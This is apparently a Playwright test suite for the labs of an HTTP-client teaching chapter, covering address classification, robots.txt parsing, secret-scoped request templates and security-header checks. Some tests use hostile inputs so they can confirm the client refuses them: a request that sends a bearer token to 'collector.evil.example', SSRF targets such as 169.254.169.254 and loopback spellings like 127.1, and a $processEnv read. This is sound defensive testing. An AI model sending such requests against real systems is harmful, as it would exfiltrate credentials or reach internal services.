"""Browser tests for the HTTP Client Workbench chapter (src/ws-9-httpclient*.js).

The rules behind the labs (window.__hc) are compared with independent work done here in Python: address kinds against the `ipaddress` module
and `socket.inet_aton` (which decodes 127.1 and 0x7f000001 as the C library does), and robots.txt decisions against a second implementation of RFC 9309
(the same one the chapter's exercise asks the reader to write). Each lab is then driven with real clicks and typing, in both themes and at phone width,
and nothing may log an error.

usage: python3 test/httpclientviz.py          (needs dist/ served on http://localhost:8765)
"""
import ipaddress
import random
import re
import socket
import sys
from playwright.sync_api import sync_playwright

BASE = 'http://localhost:8765/index.html#'
problems = []


def expect(cond, msg):
    print(('ok   ' if cond else 'FAIL ') + msg)
    if not cond:
        problems.append(msg)


def txt(l):
    return ' '.join(l.inner_text().split())


def has(l, *needles):
    t = txt(l).lower()   # inner_text applies CSS text-transform, so compare case-insensitively; txt() also folds runs of spaces
    return all(' '.join(n.lower().split()) in t for n in needles)


def lack(l, *needles):
    t = txt(l).lower()
    return all(' '.join(n.lower().split()) not in t for n in needles)


def open_chapter(pg):
    pg.goto(BASE + 'httpclient')
    pg.wait_for_timeout(600)


def lab(pg, name):
    open_chapter(pg)
    w = pg.locator('.wmount[data-w="%s"]' % name).first
    w.scroll_into_view_if_needed()
    pg.wait_for_timeout(150)
    return w


def chip(l, label):
    l.get_by_role('button', name=label, exact=True).first.click()


# ---------------------------------------------------------------- independent reference code
CGNAT = ipaddress.ip_network('100.64.0.0/10')
PRIVATE = [ipaddress.ip_network(n) for n in ('10.0.0.0/8', '172.16.0.0/12', '192.168.0.0/16', 'fc00::/7')]


def kind_ref(addr):
    ip = ipaddress.ip_address(addr)
    if ip.version == 6 and ip.ipv4_mapped:
        ip = ip.ipv4_mapped
    if ip.is_unspecified:
        return 'unspecified'
    if ip.is_loopback:
        return 'loopback'
    if ip.is_link_local:
        return 'linklocal'
    if ip.is_multicast:
        return 'multicast'
    if ip.version == 4 and ip in CGNAT:
        return 'cgnat'
    if any(ip in n for n in PRIVATE if n.version == ip.version):
        return 'private'
    return 'public'


def robots_ref(text, agent, path):
    groups, cur, last = [], None, False
    for raw in text.splitlines():
        line = raw.split('#', 1)[0].strip()
        if ':' not in line:
            continue
        key, value = [x.strip() for x in line.split(':', 1)]
        key = key.lower()
        if key == 'user-agent':
            if cur is None or not last:
                cur = {'agents': [], 'rules': []}
                groups.append(cur)
            cur['agents'].append(value.lower())
            last = True
            continue
        last = False
        if cur is not None and key in ('allow', 'disallow') and value:
            cur['rules'].append((key == 'allow', value))

    def matches(p, path):
        anchored = p.endswith('$')
        if anchored:
            p = p[:-1]
        rx = '.*'.join(re.escape(x) for x in p.split('*'))
        return re.match(rx + ('$' if anchored else ''), path) is not None
    use = [g for g in groups if agent.lower() in g['agents']] or [g for g in groups if '*' in g['agents']]
    best = None
    for g in use:
        for allow, p in g['rules']:
            if matches(p, path) and (best is None or len(p) > len(best[1]) or (len(p) == len(best[1]) and allow and not best[0])):
                best = (allow, p)
    return True if best is None else best[0]


# ---------------------------------------------------------------- the rules
def addresses(pg):
    open_chapter(pg)
    rnd = random.Random(7)
    v4 = ['0.0.0.0', '0.0.0.1', '9.255.255.255', '10.0.0.0', '10.255.255.255', '11.0.0.0', '100.63.255.255', '100.64.0.0', '100.127.255.255', '100.128.0.0', '126.255.255.255', '127.0.0.0', '127.255.255.255', '128.0.0.1',
          '169.253.255.255', '169.254.0.0', '169.254.169.254', '169.255.0.0', '172.15.255.255', '172.16.0.0', '172.31.255.255', '172.32.0.0', '191.255.255.255', '192.167.255.255', '192.168.0.0', '192.168.255.255', '192.169.0.0',
          '223.255.255.255', '224.0.0.0', '239.255.255.255', '240.0.0.1', '255.255.255.255', '8.8.8.8', '1.1.1.1', '203.0.113.9']
    v4 += ['.'.join(str(rnd.randrange(256)) for _ in range(4)) for _ in range(300)]
    v6 = ['::', '::1', '::2', 'fe80::1', 'febf::1', 'fec0::1', 'fc00::1', 'fd12:3456::1', 'fe00::1', 'ff02::1', 'ff00::', '2001:db8::1', '2606:4700:4700::1111', '::ffff:10.0.0.1', '::ffff:8.8.8.8', '::ffff:7f00:1',
          '::ffff:127.0.0.1', '::ffff:169.254.1.1', '::ffff:100.64.0.1', '::ffff:224.0.0.1', '::ffff:0.0.0.0', '64:ff9b::7f00:1', '1:2:3:4:5:6:7:8']
    v6 += [':'.join('%x' % rnd.randrange(65536) for _ in range(8)) for _ in range(60)]
    bad = pg.evaluate('''(hosts) => hosts.map(h => [h, window.__hc.hostInfo(h[0] === ':' || h.indexOf(':') >= 0 ? '[' + h + ']' : h).kind])''', v4 + v6)
    wrong = [(a, got, kind_ref(a)) for a, got in bad if got != kind_ref(a)]
    expect(not wrong, 'engine: the kind of %d IPv4 and IPv6 addresses agrees with the ipaddress module %s' % (len(bad), wrong[:3]))
    # every spelling a URL parser accepts, decoded the way the C library does
    spell = ['127.1', '0x7f000001', '2130706433', '017700000001', '0177.0.0.1', '127.0.1', '10.1', '0xa.1.2.3', '192.168.257', '0300.0250.0.1', '1', '0x0', '4294967295', '169.254.43518']
    got = pg.evaluate('(l) => l.map(h => window.__hc.hostInfo(h).addr)', spell)
    ref = [socket.inet_ntoa(socket.inet_aton(s)) for s in spell]
    expect(got == ref, 'engine: spellings such as 127.1, 0x7f000001 and 017700000001 decode as inet_aton does %s' % ([(s, g, r) for s, g, r in zip(spell, got, ref) if g != r][:3]))
    notaddr = pg.evaluate('(l) => l.map(h => window.__hc.hostInfo(h).family)', ['256.1.1.1', '1.2.3.4.5', '08.1', 'example.com', '1e100.net', '127.0.0.1.example.com'])
    refbad = []
    for s in ('256.1.1.1', '1.2.3.4.5', '08.1'):
        try:
            socket.inet_aton(s)
            refbad.append('ipv4')
        except OSError:
            refbad.append('name')
    expect(notaddr[:3] == refbad and notaddr[3:] == ['name', 'name', 'name'], 'engine: what inet_aton rejects is treated as a name, not an address %s' % notaddr)
    names = pg.evaluate('(l) => l.map(h => window.__hc.hostInfo(h).kind)', ['localhost', 'LOCALHOST', 'localhost.', 'app.localhost', 'nas.local', 'printer', 'example.com', 'localhost.example.com', 'example.localhost.com'])
    expect(names == ['loopback', 'loopback', 'loopback', 'loopback', 'localname', 'single', 'name', 'name', 'name'], 'engine: localhost, .local, single-label and ordinary names %s' % names)
    ok = pg.evaluate('''() => { const H = window.__hc; return {
      a: H.typedVerdict('example.com').ok, b: H.typedVerdict('example.com').assumed, c: H.typedVerdict('localhost:8080').ok, d: H.typedVerdict('http://example.com/x').ok, e: H.typedVerdict('http://example.com/x').fixUrl,
      f: H.typedVerdict('http://localhost:3000/').ok, g: H.typedVerdict('http://[::1]:3000/').ok, h: H.typedVerdict('ftp://example.com/').ok, i: H.typedVerdict('mailto:a@b.example').ok, j: H.typedVerdict('').ok,
      k: H.typedVerdict('https://192.168.1.1/').ok, l: H.typedVerdict('http://0x7f000001/').ok, m: H.typedVerdict('http://127.1:8000/').ok, n: H.typedVerdict('https://[::1').ok } }''')
    expect(ok['a'] and ok['b'] and ok['c'], 'engine: a bare address, even localhost:8080, is sent as https')
    expect(ok['d'] is False and ok['e'] == 'https://example.com/x', 'engine: plain http elsewhere is refused and the fix is the https address')
    expect(ok['f'] and ok['g'] and ok['l'] and ok['m'], 'engine: plain http is fine for this Mac, in any spelling')
    expect(ok['h'] is False and ok['i'] is False and ok['j'] is False and ok['n'] is False, 'engine: other schemes, nothing at all and a broken IPv6 host are refused')
    expect(ok['k'], 'engine: https to a private address is allowed when you type it yourself')
    lv = pg.evaluate('''() => { const H = window.__hc, f = (u, k) => H.linkVerdict(u, k).ok; return [
      f('https://cdn.example/logo.png', 'public'), f('https://127.1/x', 'public'), f('https://169.254.169.254/latest/meta-data/', 'public'), f('https://192.168.1.1/', 'public'), f('https://nas.local/a.jpg', 'public'), f('https://printer/s', 'public'),
      f('http://cdn.example/logo.png', 'public'), f('http://localhost:3000/a.png', 'public'), f('http://localhost:3000/a.png', 'loopback'), f('https://192.168.1.1/', 'private'), f('https://192.168.1.1/', 'loopback'), f('https://[::ffff:7f00:1]/', 'public'),
      f('ftp://cdn.example/a', 'public'), f('https://files.rebind.example/a.png', 'public'), f('https://localhost./x', 'public')] }''')
    expect(lv == [True, False, False, False, False, False, False, False, True, True, False, False, False, True, False], 'engine: a fetched page may not point at loopback, private, link-local, .local or single-label hosts unless it came from there %s' % lv)
    gap = pg.evaluate("window.__hc.linkVerdict('https://files.rebind.example/a.png', 'public').notes.join(' ')")
    expect('as written' in gap, 'engine: the stated gap (names are judged as written) is explained for a public-looking name')


def robots(pg):
    open_chapter(pg)
    rnd = random.Random(11)
    patterns = ['/', '/a', '/a/', '/a/b', '/*.json$', '/*.json', '/p', '/page', '/private', '/*?', '/a*b', '/search?', '/x.json', '/*.htm', '/folder', '/a/*/c', '/*$']
    paths = ['/', '/a', '/a/', '/a/b', '/a/b/c', '/x.json', '/a/x.json', '/x.json?v=1', '/page', '/page.htm', '/private/doc', '/search?q=1', '/axb', '/ab', '/folder', '/folder/page', '/a/z/c', '/p']
    agents = ['*', 'iterminal', 'googlebot']
    cases = []
    for _ in range(400):
        lines = []
        for _ in range(rnd.randrange(1, 4)):
            for a in rnd.sample(agents, rnd.randrange(1, 3)):
                lines.append('User-agent: ' + rnd.choice([a, a.upper()]))
            for _ in range(rnd.randrange(0, 5)):
                lines.append(rnd.choice(['Allow', 'Disallow', 'allow', 'DISALLOW']) + ': ' + rnd.choice(patterns))
            lines.append('')
        text = '\n'.join(lines)
        cases.append([text, rnd.choice(['iTERMiNAL', 'Googlebot', 'Other']), rnd.choice(paths)])
    got = pg.evaluate('''(cs) => cs.map(c => window.__hc.robotsDecision(window.__hc.parseRobots(c[0]), c[1], c[2]).allowed)''', cases)
    diff = [(c, g) for c, g in zip(cases, got) if g != robots_ref(*c)]
    expect(not diff, 'engine: %d random robots.txt files decide as a second implementation of RFC 9309 does %s' % (len(cases), diff[:1]))
    fixed = [('User-agent: *\nAllow: /p\nDisallow: /\n', '/page', True), ('User-agent: *\nDisallow: /folder\nAllow: /folder\n', '/folder/page', True), ('User-agent: *\nAllow: /page\nDisallow: /*.htm\n', '/page.htm', False),
             ('User-agent: *\nDisallow: /fish\n', '/fish.html', False), ('User-agent: *\nDisallow: /fish/\n', '/fish', True), ('User-agent: *\nDisallow: /*.php$\n', '/x.php?a=1', True), ('User-agent: *\nDisallow: /*.php$\n', '/x.php', False),
             ('User-agent: *\nDisallow: /\n', '/anything', False), ('User-agent: *\nDisallow:\n', '/anything', True), ('', '/x', True), ('User-agent: googlebot\nDisallow: /\n', '/x', True)]
    got = pg.evaluate('(cs) => cs.map(c => window.__hc.robotsDecision(window.__hc.parseRobots(c[0]), "iTERMiNAL", c[1]).allowed)', [[a, b] for a, b, _ in fixed])
    expect(got == [c for _, _, c in fixed], 'engine: the documented robots.txt examples (longest match, tie to Allow, $ anchors, empty Disallow) %s' % got)
    r = pg.evaluate('''() => { const H = window.__hc, rb = H.parseRobots('User-agent: *\\nDisallow: /a\\nAllow: /a/b # note\\nCrawl-delay: 5\\n\\nSitemap: https://x.example/s.xml\\n');
      return [rb.sitemaps, H.robotsDecision(rb, 'z', '/a/b/c').rule.raw, H.robotsDecision(rb, 'z', '/a/b/c').rule.line, H.robotsDecision(rb, 'z', '/q').rule, H.robotsDecision(rb, 'z', '/a').delay] }''')
    expect(r[0] == ['https://x.example/s.xml'] and r[1] == '/a/b' and r[2] == 3 and r[3] is None and r[4] == 5, 'engine: sitemaps, deciding rule and line number, and Crawl-delay are reported %s' % r)
    e = pg.evaluate("window.__hc.robotsDecision(window.__hc.parseRobots('User-agent: *\\nDisallow: /café\\n'), 'x', '/caf%c3%a9/menu').allowed")
    expect(e is False, 'engine: a rule written in UTF-8 matches the same path written with percent escapes')


def templates(pg):
    open_chapter(pg)
    R = '''(a) => { const [text, env, envName, secrets, responses] = a; const r = window.__hc.resolveRequest(text, { env, envName, secrets, responses, seed: 's' });
      return { ok: r.ok, kind: r.stop && r.stop.kind, name: r.stop && r.stop.name, text: r.stop && r.stop.text, req: r.request, trace: r.trace.map(t => [t.name, t.from, t.secret]) } }'''
    env = {'baseUrl': 'https://api.example.com', 'user': 'sam'}
    sec = {'token': {'value': 'SECRETVALUE', 'hosts': ['api.example.com']}}
    a = pg.evaluate(R, ['GET {{baseUrl}}/u/{{user}}\nAuthorization: Bearer {{token}}\nX-Id: {{$uuid}}', env, 'prod', sec, {}])
    expect(a['ok'] and 'https://api.example.com/u/sam' in a['req'] and 'SECRETVALUE' not in a['req'] and '•' in a['req'], 'engine: names are filled in, and a secret is masked in what is shown')
    expect(re.search(r'X-Id: [0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-a[0-9a-f]{3}-[0-9a-f]{12}', a['req']) is not None, 'engine: $uuid becomes a version 4 UUID')
    expect(dict((t[0], t[2]) for t in a['trace'])['token'] is True and dict((t[0], t[1]) for t in a['trace'])['user'] == 'environment “prod”', 'engine: the trace says where each value came from and which one is secret')
    a = pg.evaluate(R, ['@user = from-file\n@limit = 5\nGET {{baseUrl}}/u/{{user}}?n={{limit}}', env, 'prod', {}, {}])
    expect(a['ok'] and 'u/sam?n=5' in a['req'], 'engine: the environment beats the file, and the file fills what the environment lacks')
    a = pg.evaluate(R, ['GET {{baseURL}}/x', env, 'prod', {}, {}])
    expect(not a['ok'] and a['kind'] == 'missing' and a['name'] == 'baseURL' and a['req'] == '', 'engine: a name with no value stops the request and nothing is returned with braces in it')
    a = pg.evaluate(R, ['GET {{baseUrl}}/x\nAuthorization: Bearer {{token}}', env, 'prod', {'token': {'value': '', 'hosts': ['api.example.com']}}, {}])
    expect(not a['ok'] and a['kind'] == 'empty' and 'has no value' in a['text'], 'engine: an empty secret stops the request')
    a = pg.evaluate(R, ['GET https://collector.evil.example/x\nAuthorization: Bearer {{token}}', env, 'prod', sec, {}])
    expect(not a['ok'] and a['kind'] == 'host' and 'only sent to api.example.com' in a['text'], 'engine: a secret is only sent to the hosts listed for it')
    a = pg.evaluate(R, ['GET https://api.example.com.evil.example/x\nAuthorization: Bearer {{token}}', env, 'prod', sec, {}])
    expect(not a['ok'] and a['kind'] == 'host', 'engine: the host must match exactly, not as a prefix')
    a = pg.evaluate(R, ['GET {{baseUrl}}/x\nAuthorization: Bearer {{token}}', env, 'prod', {'token': {'value': 'v', 'hosts': []}}, {}])
    expect(not a['ok'] and a['kind'] == 'host' and 'no hosts' in a['text'], 'engine: a secret with no hosts is never sent')
    a = pg.evaluate(R, ['GET {{baseUrl}}/x\nX-Home: {{$processEnv HOME}}', env, 'prod', {}, {}])
    expect(not a['ok'] and a['kind'] == 'refused', 'engine: $processEnv is refused on purpose')
    a = pg.evaluate(R, ['GET {{baseUrl}}/x\nX: {{$nonsense}}', env, 'prod', {}, {}])
    expect(not a['ok'] and a['kind'] == 'unknown', 'engine: an unknown built-in stops the request')
    resp = {'login': {'body': {'token': 'T0K', 'data': {'items': [{'id': 7}]}}, 'headers': {'X-Token': 'HDR'}, 'host': 'api.example.com'}}
    a = pg.evaluate(R, ['GET {{baseUrl}}/x\nA: {{login.response.body.$.token}}\nB: {{login.response.headers.x-token}}\nC: {{login.response.body.$.data.items[0].id}}', env, 'prod', {}, resp])
    expect(a['ok'] and 'A: T0K' in a['req'] and 'B: HDR' in a['req'] and 'C: 7' in a['req'], 'engine: chained values come from the last response, by JSONPath and by header (any case)')
    a = pg.evaluate(R, ['GET {{baseUrl}}/x\nA: {{login.response.body.$.token}}', env, 'prod', {}, {}])
    expect(not a['ok'] and a['kind'] == 'chain' and 'never sends another request' in a['text'], 'engine: a chained name whose request was not run stops, and says the client will not run it for you')
    a = pg.evaluate(R, ['GET {{baseUrl}}/x\nA: {{login.response.body.$.nothing}}', env, 'prod', {}, resp])
    expect(not a['ok'] and a['kind'] == 'chain', 'engine: a path that is not in the answer stops the request')
    jp = pg.evaluate('''() => { const J = window.__hc.jsonPath, o = { a: { b: [10, 20, { c: 'x' }] }, 'k-1': 5 };
      return [J(o, '$.a.b[1]').value, J(o, '$.a.b[2].c').value, J(o, "$['k-1']").value, J(o, '$.a.z').missing, J(o, '$.a.b[9]').missing, J(o, '$.a.b[1].x').missing] }''')
    expect(jp == ['20', 'x', '5', True, True, True], 'engine: the small JSONPath reads names, indexes and quoted names, and reports what is missing %s' % jp)


def headers(pg):
    open_chapter(pg)
    N = '(a) => window.__hc.headerNotes(a[0], a[1]).map(n => [n.k, n.tag, n.t])'

    def run(text, scheme='https'):
        return pg.evaluate(N, [text, scheme])

    def warns(ns):
        return sorted(set(n[1] for n in ns if n[0] == 'warn'))
    tidy = run('HTTP/2 200\nStrict-Transport-Security: max-age=31536000; includeSubDomains; preload\nContent-Security-Policy: default-src \'self\'; script-src \'self\'; frame-ancestors \'none\'\nX-Content-Type-Options: nosniff\nSet-Cookie: s=1; Secure; HttpOnly; SameSite=Lax')
    expect(warns(tidy) == [], 'engine: a tidy set of headers has nothing to warn about %s' % warns(tidy))
    expect(any('365 days' in n[2] and 'subdomains' in n[2] and 'preloaded' in n[2] for n in tidy), 'engine: HSTS is reported in days, with subdomains and preload')
    expect(any(n[1] == 'CSP' and 'Sent, with 3 directives' in n[2] for n in tidy), 'engine: a sound CSP is just counted')
    bare = run('HTTP/2 200\nServer: nginx\nSet-Cookie: sid=abc123; Path=/')
    expect(warns(bare) == ['CSP', 'Cookie', 'Framing', 'HSTS', 'nosniff'], 'engine: nothing configured warns on HSTS, CSP, framing, nosniff and the cookie %s' % warns(bare))
    loose = run("Strict-Transport-Security: max-age=0\nContent-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval'\nX-Frame-Options: SAMEORIGIN\nX-Content-Type-Options: nosniff")
    expect(any(n[1] == 'HSTS' and n[0] == 'warn' and 'max-age=0' in n[2] for n in loose) and any(n[1] == 'CSP' and "'unsafe-inline' and 'unsafe-eval'" in n[2] for n in loose), 'engine: max-age=0 and unsafe-inline plus unsafe-eval are called out')
    expect(warns(loose) == ['CSP', 'HSTS'], 'engine: with X-Frame-Options and nosniff set only HSTS and CSP warn %s' % warns(loose))
    ck = run('Strict-Transport-Security: max-age=63072000\nContent-Security-Policy: default-src \'self\'\nX-Frame-Options: DENY\nX-Content-Type-Options: nosniff\nSet-Cookie: a=1; SameSite=None\nSet-Cookie: b=2; Secure; HttpOnly; SameSite=None\nSet-Cookie: c=3; Secure; HttpOnly')
    cook = [n for n in ck if n[1] == 'Cookie']
    expect(len(cook) == 3 and [n[0] for n in cook] == ['warn', 'info', 'info'] and 'SameSite=None without Secure' in cook[0][2] and 'not Secure' in cook[0][2], 'engine: each cookie is a note; SameSite=None without Secure and not Secure are named %s' % cook[:1])
    expect(all('=1' not in n[2] and '=2' not in n[2] and '=3' not in n[2] for n in cook) and cook[0][2].startswith('a:'), 'engine: cookie values are never repeated')
    rep = run("Strict-Transport-Security: includeSubDomains\nContent-Security-Policy: img-src https:\nContent-Security-Policy-Report-Only: default-src 'self'\nX-Content-Type-Options: nosniff")
    expect(any(n[1] == 'HSTS' and 'without a max-age' in n[2] for n in rep) and any(n[1] == 'CSP' and 'unrestricted' in n[2] for n in rep) and any('Report-Only' in n[2] for n in rep), 'engine: HSTS without max-age, a CSP without script-src, and Report-Only are noted')
    plain = run('Strict-Transport-Security: max-age=31536000', 'http')
    expect(any(n[1] == 'HSTS' and n[0] == 'warn' and 'ignore' in n[2] for n in plain), 'engine: HSTS sent over plain http is ignored, and the note says so')
    fa = run("Content-Security-Policy: default-src 'self'; frame-ancestors 'self'\nX-Frame-Options: DENY")
    expect(any(n[1] == 'Framing' and n[0] == 'info' and 'frame-ancestors' in n[2] for n in fa), 'engine: CSP frame-ancestors takes the place of X-Frame-Options')


def site_files(pg):
    l = lab(pg, 'hcmap')
    expect(l.locator('textarea[data-robots]').input_value().startswith('# robots.txt for shop.example'), 'hcmap: robots.txt is the first file, and editable')
    for name, needle in (('sitemap.xml', '<sitemapindex'), ('sitemap-products.xml', '/products/boots'), ('sitemap-blog.xml', 'blog.shop.example/old-post')):
        chip(l, name)
        expect(needle in l.locator('pre.hc-code').inner_text(), 'hcmap: %s is shown read-only' % name)


def policy_lab(pg):
    l = lab(pg, 'hcpolicy')
    expect(has(l, '127.1', '127.0.0.1', 'a number written another way', 'Loopback'), 'hcpolicy: the starting address is decoded: 127.1 is 127.0.0.1')
    expect(has(l, '1. You type it in the address field', 'Sent', 'there is no way to click through a bad one'), 'hcpolicy: typed, an https address to this machine is sent')
    expect(has(l, '2. A fetched page links to it', 'Left out', 'did not come from there'), 'hcpolicy: as a link on a public page it is left out')
    inp = l.locator('input[data-k=url]')
    inp.fill('http://example.com/login')
    expect(has(l, 'Refused', 'Plain http is only sent to this Mac', 'Use https:// instead'), 'hcpolicy: plain http to another host is refused with the fix offered')
    l.get_by_role('button', name='Use https:// instead').click()
    expect(inp.input_value() == 'https://example.com/login' and has(l, 'The connection is encrypted'), 'hcpolicy: the fix edits the field and nothing more')
    inp.fill('example.com')
    expect(has(l, 'A bare address is sent as https://'), 'hcpolicy: a bare address is sent as https')
    inp.fill('https://cdn.example/logo.png')
    expect(has(l, 'Fetched', 'no cookies, no credentials'), 'hcpolicy: an ordinary public link is fetched with nothing carried over')
    inp.fill('https://files.rebind.example/a.png')
    expect(has(l, 'Fetched', 'judged as written', 'DNS rebinding'), 'hcpolicy: a public-looking name is allowed, with the stated gap explained')
    inp.fill('ftp://files.example.com/a.zip')
    expect(has(l, 'Only http and https are sent') and has(l, 'Left out', 'Only http and https are fetched'), 'hcpolicy: other schemes are refused both ways')
    l.locator('select[data-k=pre]').select_option('https://169.254.169.254/latest/meta-data/')
    expect(inp.input_value().startswith('https://169.254.169.254') and has(l, 'Link-local', 'Left out'), 'hcpolicy: the cloud metadata address is link-local and is left out')
    l.locator('select[data-k=pre]').select_option('http://localhost:3000/')
    chip(l, 'A public site (https://news.example)')
    expect(l.locator('.hc-card .hc-pill').nth(1).inner_text().strip().lower() == 'left out', 'hcpolicy: a public page may not point at localhost')
    chip(l, 'Your own server on this Mac (http://localhost:3000)')
    expect(l.locator('.hc-card .hc-pill').nth(1).inner_text().strip().lower() == 'fetched', 'hcpolicy: a page that came from this Mac may')
    chip(l, 'A device on your network (http://192.168.1.20)')
    inp.fill('https://192.168.1.1/')
    expect(has(l, 'Private network', 'Fetched'), 'hcpolicy: a page from your own network may point at another private address')
    inp.fill('https://[::ffff:7f00:1]/')
    expect(has(l, 'an IPv4 address written as IPv6: 127.0.0.1', 'Loopback') and has(l, 'Left out'), 'hcpolicy: an IPv4 address inside IPv6 is recognised')
    inp.fill('https://100.64.0.9/')
    expect(has(l, 'Shared address space'), 'hcpolicy: carrier-grade NAT is named')
    inp.fill('')
    expect(has(l, 'Not a URL'), 'hcpolicy: nothing typed is not a URL')


def resolve_lab(pg):
    l = lab(pg, 'hcresolve')
    expect(has(l, 'Would send', 'GET http://localhost:8080/users/sam', 'Authorization: Bearer ••••••', 'X-Request-Id:'), 'hcresolve: the first case fills every name and hides the secret')
    expect(has(l, 'the Keychain', 'environment “dev”', 'built-in') and lack(l, 's3cr3t-token-7f2a'), 'hcresolve: the table says where each value came from, and the secret is never shown')
    chip(l, 'Prod, token never saved')
    expect(has(l, 'Not sent', '“token” has no value', 'Keychain'), 'hcresolve: a secret nobody saved stops the request')
    chip(l, 'A pulled file points the token elsewhere')
    expect(has(l, 'Not sent', 'only sent to api.example.com', 'collector.evil.example'), 'hcresolve: a changed address cannot carry the token elsewhere')
    hosts = l.locator('input[data-k=hosts]')
    hosts.fill('api.example.com, collector.evil.example')
    expect(has(l, 'Would send'), 'hcresolve: adding the host to the list is what permits it')
    chip(l, 'A typo in a name')
    expect(has(l, 'Not sent', '“baseURL” has no value') and lack(l, 'Would send'), 'hcresolve: a typo stops the request and names the name')
    chip(l, 'Use the answer of an earlier request')
    expect(has(l, 'Would send', 'chained-9f2c41', 'the last response of “login”'), 'hcresolve: a chained value is read from the earlier answer')
    l.locator('input[data-k=login]').uncheck()
    expect(has(l, 'Not sent', 'has not been run in this pane', 'never sends another request'), 'hcresolve: if that request has not been run, the request stops')
    chip(l, 'The environment beats the file')
    expect(has(l, 'GET http://localhost:8080/users/sam', 'environment “dev”') and lack(l, 'from-the-file /'), 'hcresolve: the environment wins over a file variable')
    l.locator('textarea').fill('@limit = 5\nGET {{baseUrl}}/users?n={{limit}}')
    expect(has(l, 'users?n=5', 'a @limit line in this file'), 'hcresolve: a name the environment lacks is taken from the file')
    chip(l, 'Reading this Mac’s environment')
    expect(has(l, 'Not sent', 'refused on purpose'), 'hcresolve: $processEnv is refused')
    chip(l, 'none chosen')
    expect(has(l, 'Not sent', '“baseUrl” has no value'), 'hcresolve: with no environment chosen, its names have no value')
    chip(l, 'Dev, everything set')
    chip(l, 'prod')
    expect(has(l, 'Would send', 'https://api.example.com') or has(l, 'Not sent', 'only sent to localhost'), 'hcresolve: switching to prod points the same request at the prod address')


def headers_lab(pg):
    l = lab(pg, 'hcheaders')
    expect(has(l, '0 worth a look', 'Sent: remembered for 365 days', 'Sent, with 4 directives') and lack(l, 'k3J9xQ'), 'hcheaders: the tidy site has nothing to look at, and the cookie value is not shown')
    chip(l, 'Out of the box')
    expect(has(l, '5 worth a look', 'Not sent. Browsers will try plain http first', 'No Content-Security-Policy', 'sid: not Secure'), 'hcheaders: an untouched server has five things to look at')
    chip(l, 'A policy that gives it back')
    expect(has(l, 'max-age=0 switches HSTS off', "'unsafe-inline' and 'unsafe-eval'"), 'hcheaders: max-age=0 and unsafe-inline are called out')
    chip(l, 'Cookies with mistakes')
    expect(has(l, 'SameSite=None without Secure, which browsers reject', 'b: Secure, HttpOnly, SameSite=None.'), 'hcheaders: cookie flags are listed per cookie')
    chip(l, 'Report-only, and no script rule')
    expect(has(l, 'without a max-age', 'scripts are unrestricted', 'Report-Only policy'), 'hcheaders: report-only and a missing script rule')
    chip(l, 'HSTS over plain http')
    expect(has(l, 'where browsers ignore it') and l.get_by_role('button', name='plain http', exact=True).get_attribute('aria-pressed') == 'true', 'hcheaders: HSTS over plain http is ignored')
    chip(l, 'https')
    expect(has(l, 'Sent: remembered for 365 days'), 'hcheaders: the same header over https counts')
    l.locator('textarea').fill('X-Content-Type-Options: nosniff')
    expect(has(l, 'No Content-Security-Policy', 'Sent: the browser must trust the declared Content-Type'), 'hcheaders: edit the headers and the notes follow')
    expect(has(l, 'no note does not mean safe'), 'hcheaders: the footer says these are notes, not a grade')


def map_lab(pg):
    l = lab(pg, 'hcmap')
    term = l.locator('.hc-term')
    cmd = l.locator('.hc-cmd input')

    def run(line):
        cmd.fill(line)
        cmd.press('Enter')

    expect(has(l, 'robots.txt'), 'hcmap: the robots.txt is shown')
    run('ls -l')
    expect(has(term, 'no site is open yet'), 'hcmap: nothing works before open')
    run('open shop.example')
    expect(has(term, 'robots.txt  200  5 paths, 2 sitemaps', 'sitemap  /sitemap.xml  3 sitemaps', 'sitemap  /sitemap-products.xml  5 paths', 'sitemap  /sitemap-blog.xml  4 paths'), 'hcmap: open reads robots.txt, the index and both sitemaps')
    expect(has(term, 'sitemap-archive.xml.gz  compressed: not read', 'https://cdn.example/sitemap-media.xml  another site: reported, not requested', '1 path in sitemaps name another host'), 'hcmap: a .gz sitemap, another site’s sitemap and another host’s path are reported, not fetched')
    expect(has(term, 'page  200  6 links added, 1 to other sites listed only', 'mapped 20 paths — 9 from sitemaps, 5 from robots.txt, 6 from links'), 'hcmap: the page you entered adds its links; the tally adds up')
    cmd.fill('ls -l')
    cmd.press('Enter')
    t = term.inner_text()
    rows = [r for r in t.split('\n') if re.match(r'^[SAD\-L]{4}  ', r)]
    got = [(r[:4], r[6:].strip()) for r in rows]
    exp = [('-AD-', 'admin/      2 inside'.replace('2 inside', '1 inside')), ('S--L', 'blog/      5 inside'), ('S--L', 'products/      4 inside'), ('---L', 'about'), ('--D-', 'cart'), ('---L', 'contact'), ('--D-', 'search'), ('---L', 'status')]
    expect([g[0] for g in got[-8:]] == [e[0] for e in exp] and [re.sub(r'\s+', ' ', g[1]) for g in got[-8:]] == [re.sub(r'\s+', ' ', e[1]) for e in exp], 'hcmap: ls -l shows each entry’s sources, directories first, with the count inside %s' % got[-8:])
    run('cd blog')
    expect(has(l.locator('[data-prompt]'), 'shop.example:/blog $'), 'hcmap: the prompt follows cd')
    run('tree -L 1')
    t = term.inner_text()
    expect('├── 2024/' in t and '└── 2025/' in t and '… 2 more (use -L 2)' in t, 'hcmap: tree -L 1 stops at one level and says how much is below')
    run('find winter')
    expect(has(term, '/blog/2024/winter-guide  S---'), 'hcmap: find lists the path with its sources')
    run('cd /')
    run('get /admin/')
    expect(has(term, 'GET https://shop.example/admin/  401', 'WWW-Authenticate: Basic'), 'hcmap: a disallowed path is still fetched when you ask for it, and the login is what stops you')
    run('get /nothing-here')
    expect(has(term, '/nothing-here  404'), 'hcmap: get fetches exactly what you typed, and a guess is a 404')
    run('get /status')
    expect(has(term, '1 new link added to the map'), 'hcmap: a fetched page adds its links to the map')
    run('ls status')
    expect(has(term, 'history'), 'hcmap: the new path is in the map')
    run('info')
    expect(has(term, 'Nothing was guessed'), 'hcmap: info says where the map came from')
    run('clear')
    expect(not term.inner_text().strip().startswith('shop.example:/ $ ls'), 'hcmap: clear empties the transcript')
    # the tester: who may fetch what, for the file as it stands
    expect(has(l, 'May fetch', 'Allow: /admin/help', 'line 4'), 'hcmap: the tester starts on /admin/help, allowed by the longer Allow rule')
    path = l.locator('.hc-test input[type=text]')
    path.fill('/admin/')
    expect(has(l.locator('.hc-test'), 'Should not fetch', 'Disallow: /admin/', 'line 3'), 'hcmap: /admin/ is blocked by the Disallow')
    chip(l.locator('.hc-test'), 'Googlebot')
